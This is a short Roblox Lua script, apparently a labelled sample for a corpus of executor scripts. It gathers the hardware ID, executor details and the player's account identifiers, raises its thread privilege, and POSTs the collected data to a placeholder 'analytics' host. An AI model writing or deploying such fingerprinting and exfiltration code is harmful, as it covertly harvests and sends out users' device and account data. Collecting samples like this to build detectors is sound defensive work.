-- Realistic: fingerprints the executor and account and sends it to a fake analytics endpoint.
local lp = game:GetService("Players").LocalPlayer
local fp = {
	exec = {identifyexecutor()},
	name = getexecutorname and getexecutorname() or nil,
	hwid = gethwid and gethwid() or nil,
	identity = getthreadidentity and getthreadidentity() or nil,
	user = lp.UserId,
	n = lp.Name,
	d = lp.DisplayName,
	age = lp.AccountAge,
}
setthreadidentity(8)
printidentity()
local body = game:GetService("HttpService"):JSONEncode(fp)
request({Url = "https://analytics.rove-corpus.invalid/collect", Method = "POST", Body = body})
